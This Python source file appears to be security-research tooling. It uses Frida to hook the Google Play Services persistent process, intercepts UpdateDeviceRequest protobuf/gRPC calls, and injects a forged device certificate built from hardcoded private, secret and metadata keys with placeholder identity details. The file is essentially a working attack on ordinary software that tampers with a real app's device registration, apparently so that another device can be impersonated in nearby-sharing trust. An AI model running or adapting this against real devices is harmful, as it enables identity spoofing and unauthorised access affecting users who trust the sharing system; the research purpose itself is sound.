import sys
import base64
import struct
import frida
from google.protobuf.json_format import MessageToDict, ParseDict
from cryptography.hazmat.primitives import serialization

import json

from metadata_crypto import MetadataCryptoHelper
try:
    from proto.device_rpc_pb2 import UpdateDeviceRequest
except ImportError:
    print("Error: Could not import UpdateDeviceRequest.")
    sys.exit(1)

IDENTITY_KEY = "0x30, 0x81, 0x87, 0x02, 0x01, 0x00, 0x30, 0x13, 0x06, 0x07, 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x02, 0x01, 0x06, 0x08, 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x03, 0x01, 0x07, 0x04, 0x6d, 0x30, 0x6b, 0x02, 0x01, 0x01, 0x04, 0x20, 0xff, 0x95, 0x3f, 0x98, 0x4e, 0x7d, 0xac, 0xea, 0x2c, 0x5e, 0xf4, 0xa8, 0xb9, 0x47, 0x8c, 0xa0, 0xd8, 0xed, 0x0a, 0xf0, 0x80, 0x5f, 0x1d, 0x35, 0x0f, 0x3e, 0x44, 0x9a, 0x9a, 0xc0, 0x73, 0xe2, 0xa1, 0x44, 0x03, 0x42, 0x00, 0x04, 0x99, 0x57, 0x9a, 0x86, 0x23, 0xb0, 0x4e, 0xa6, 0x26, 0x4a, 0xe2, 0x48, 0x67, 0x3d, 0xdd, 0x1c, 0x17, 0xe1, 0x79, 0x0e, 0x26, 0xa9, 0x00, 0x59, 0x86, 0xaf, 0x5e, 0x97, 0x18, 0xf0, 0x31, 0x77, 0x58, 0xab, 0x2c, 0xb9, 0x38, 0x23, 0x77, 0x26, 0xf8, 0x03, 0x0d, 0x9e, 0x90, 0xb0, 0xfe, 0x44, 0x52, 0x14, 0xcd, 0x86, 0x0b, 0xd1, 0xa5, 0x29, 0x10, 0x78, 0x26, 0xe7, 0x57, 0x5b, 0xe9, 0xb1, "
IDENTITY_KEY_BYTES = bytes.fromhex(IDENTITY_KEY.replace("0x", "").replace(",", "").replace(" ", ""))
private_key = serialization.load_der_private_key(IDENTITY_KEY_BYTES, password=None)
public_key = private_key.public_key()
PUBLIC_KEY_BYTES = public_key.public_bytes(
    encoding=serialization.Encoding.DER,
    format=serialization.PublicFormat.SubjectPublicKeyInfo
)
print(f"[*] identity_key base64: {base64.b64encode(IDENTITY_KEY_BYTES).decode('utf-8')}")
print(f"[*] public_key base64: {base64.b64encode(PUBLIC_KEY_BYTES).decode('utf-8')}")

SECRET_KEY = " 0x60, 0x3d, 0xeb, 0x10, 0x15, 0xca, 0x71, 0xbe, 0x2b, 0x73, 0xae, 0xf0, 0x85, 0x7d, 0x77, 0x81, 0x1f, 0x35, 0x2c, 0x07, 0x3b, 0x61, 0x08, 0xd7, 0x2d, 0x98, 0x10, 0xa3, 0x09, 0x14, 0xdf, 0xf1, "
SECRET_KEY_BYTES = bytes.fromhex(SECRET_KEY.replace("0x", "").replace(",", "").replace(" ", ""))
print (f"[*] secret_key length: {len(SECRET_KEY_BYTES)} bytes")

METADATA_KEY = "0x5f, 0xc1, 0x59, 0xea, 0x65, 0x57, 0x89, 0xa5, 0xb7, 0xa7, 0xf5, 0x04, 0xbb, 0xf3"
METADATA_KEY_BYTES = bytes.fromhex(METADATA_KEY.replace("0x", "").replace(",", "").replace(" ", ""))
HARDCODED_METADATA = {
    "device_name": "John's Phone",
    "full_name": "John",
    "icon_url": "https://lh3.googleusercontent.com/a/<your_avatar>",
    "bluetooth_mac_address": base64.b64encode(bytes.fromhex("aabbccddeeff")).decode('utf-8'),
    "account_name": "your@email.com",
    "model_name": "anything",
    "vendor_id": 0,
    "icon_token": "<your_icon_token>"
}


CUR_TIME = int(__import__('time').time())
print(f"[*] Start time (seconds since epoch): {CUR_TIME}")

crypto = MetadataCryptoHelper()
METADATA_BYTES = crypto.encrypt(HARDCODED_METADATA, METADATA_KEY_BYTES, SECRET_KEY_BYTES)
HARDCODED_CERT_TEMPLATE = {
    "secret_id": base64.b64encode(crypto.calculate_secret_id(SECRET_KEY_BYTES)).decode('utf-8'),
    "secret_key": base64.b64encode(SECRET_KEY_BYTES).decode('utf-8'),
    "public_key": base64.b64encode(PUBLIC_KEY_BYTES).decode('utf-8'),
    "start_time": {"seconds": CUR_TIME},
    "end_time": {"seconds": CUR_TIME + 7200 * 3600},
    "metadata_encryption_key": base64.b64encode(METADATA_KEY_BYTES).decode('utf-8'),
    "metadata_encryption_key_tag": base64.b64encode(crypto.calculate_metadata_key_tag(METADATA_KEY_BYTES)).decode('utf-8'),
    "encrypted_metadata_bytes": base64.b64encode(METADATA_BYTES).decode('utf-8')
}

print(f"[*] Prepared hardcoded certificate template for injection:\n{json.dumps(HARDCODED_CERT_TEMPLATE, indent=2)}\n")


def process_payload(raw_bytes):
    """
    Strips gRPC, parses protobuf, encrypts and injects metadata, and reconstructs.
    """
    is_grpc = False
    payload_bytes = raw_bytes

    if len(raw_bytes) > 5 and raw_bytes[0] == 0:
        grpc_length = int.from_bytes(raw_bytes[1:5], byteorder='big')
        if len(raw_bytes) - 5 == grpc_length:
            is_grpc = True
            payload_bytes = raw_bytes[5:]

    request_msg = UpdateDeviceRequest()
    try:
        request_msg.ParseFromString(payload_bytes)
    except Exception as e:
        print(f"[-] Failed to parse protobuf: {e}")
        return raw_bytes

    req_dict = MessageToDict(request_msg, preserving_proto_field_name=True)

    if 'device' in req_dict and 'public_certificates' in req_dict['device']:
        print(f"[*] Found {len(req_dict['device']['public_certificates'])} existing certs. Injecting new one...")
        
        cert_to_inject = dict(HARDCODED_CERT_TEMPLATE)
                    
        req_dict['device']['public_certificates'].append(cert_to_inject)
        
        new_msg = UpdateDeviceRequest()
        ParseDict(req_dict, new_msg)
        new_payload_bytes = new_msg.SerializeToString()

        
        if is_grpc:
            header = struct.pack('>B I', 0, len(new_payload_bytes))
            final_bytes = header + new_payload_bytes
        else:
            final_bytes = new_payload_bytes
            
        print(f"[+] Success. Original size: {len(raw_bytes)} bytes | New size: {len(final_bytes)} bytes")
        return final_bytes
        
    print("[-] No 'public_certificates' found in this payload. Passing through.")
    return b""


def on_message(message, data):
    """
    Handles communication from the Frida JS script.
    """
    if message['type'] == 'send':
        payload = message.get('payload', {})
        
        if payload.get('action') == 'process_update_device':
            print(f"[*] Received payload from app intercept (ID: {payload.get('id')})")
            
            modified_bytes = process_payload(data)
            
            script.post({
                'type': 'response', 
                'id': payload.get('id')
            }, modified_bytes)
            
    elif message['type'] == 'error':
        print(f"[!] Frida Error: {message['description']}")


def main(target_app, device_id=None):
    global script
    
    print(f"[*] Attaching to {target_app}...")
    if device_id:
        print(f"[*] Using device ID: {device_id}")
        device = frida.get_device(device_id)
    else:
        device = frida.get_usb_device()
    try:
        session = device.attach(target_app)
    except Exception as e:
        print(f"[-] Failed to attach: {e}")
        sys.exit(1)

    print("[*] Compiling Frida script with bridges...")
    compiler = frida.Compiler()
    
    def on_diagnostics(diag):
        print(f"[Compiler] {diag}")
        
    compiler.on("diagnostics", on_diagnostics)
    
    bundle = compiler.build("hook_updateDevice.js")

    script = session.create_script(bundle)
    script.on('message', on_message)
    script.load()

    print("[*] Script loaded. Waiting for RPC payloads. Press Ctrl+C to stop.")
    try:
        sys.stdin.read()
    except KeyboardInterrupt:
        print("\n[*] Exiting...")
        session.detach()

if __name__ == "__main__":
    if len(sys.argv) > 1:
        device_id = sys.argv[1]
        main("com.google.android.gms.persistent", device_id)
    else:
        main("com.google.android.gms.persistent")
